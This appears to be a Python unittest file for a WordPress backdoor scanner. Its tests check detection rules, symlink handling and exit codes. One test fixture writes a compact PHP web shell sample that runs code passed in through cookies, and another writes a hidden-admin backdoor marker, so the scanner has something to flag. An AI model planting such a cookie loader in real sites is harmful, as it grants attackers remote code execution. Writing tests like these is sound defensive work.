import importlib.util
import os
from pathlib import Path
import tempfile
import unittest
from unittest.mock import patch


spec = importlib.util.spec_from_file_location(
    "scanner", Path(__file__).with_name("wordpress-security-scan.py"))
scanner = importlib.util.module_from_spec(spec)
spec.loader.exec_module(scanner)


class ScanTests(unittest.TestCase):
    def test_backdoors_and_uploads_are_reported_without_execution(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            uploads = root / "wp-content" / "uploads"
            uploads.mkdir(parents=True)
            (root / "plugin.php").write_bytes(b"<?php\nget_option('_pre_user_id');")
            (uploads / "shell.php").write_bytes(
                b'<?php $jar=$_COOKIE; $fn=$jar[x]; $run=$fn("",$jar[y]); $run();')
            result = scanner.scan_tree(root)
            rules = {item["rule"] for item in result["findings"]}
            self.assertEqual(rules, {"hidden-admin-backdoor", "cookie-code-loader",
                                     "executable-upload-review"})
            self.assertEqual(result["findings"][0]["line"], 2)
            self.assertFalse(result["errors"])

    def test_ordinary_php_and_cookie_access_do_not_trigger(self):
        with tempfile.TemporaryDirectory() as directory:
            (Path(directory) / "normal.php").write_bytes(
                b"<?php $cookie = $_COOKIE['session']; echo htmlspecialchars($cookie);")
            result = scanner.scan_tree(directory)
            self.assertEqual(result["filesScanned"], 1)
            self.assertEqual(result["findings"], [])

    def test_scan_error_is_not_a_clean_result(self):
        with tempfile.TemporaryDirectory() as directory:
            (Path(directory) / "large.php").write_bytes(b"x" * 32)
            with patch.object(scanner, "MAX_BYTES", 16):
                result = scanner.scan_tree(directory)
            self.assertEqual(result["filesScanned"], 0)
            self.assertEqual(len(result["errors"]), 1)
            with patch.object(scanner, "scan_fleet", return_value=[result]), \
                    patch("sys.argv", ["scanner", "--fleet"]), patch("builtins.print"):
                self.assertEqual(scanner.main(), 2)

    @unittest.skipUnless(hasattr(os, "O_NOFOLLOW"), "Linux host scanner")
    def test_symlink_target_is_not_read(self):
        with tempfile.TemporaryDirectory() as directory, tempfile.TemporaryDirectory() as outside:
            target = Path(outside) / "secret.php"
            target.write_bytes(b"WORDPRESS_ADMIN_USER")
            (Path(directory) / "linked.php").symlink_to(target)
            result = scanner.scan_tree(directory)
            self.assertEqual(result["filesScanned"], 0)
            self.assertEqual([item["rule"] for item in result["findings"]], ["symlink-review"])

    def test_findings_require_review_exit_code(self):
        result = {"errors": [], "findings": [{"rule": "hidden-admin-backdoor"}]}
        with patch.object(scanner, "scan_fleet", return_value=[result]), \
                patch("sys.argv", ["scanner", "--fleet"]), patch("builtins.print"):
            self.assertEqual(scanner.main(), 1)


if __name__ == "__main__":
    unittest.main()
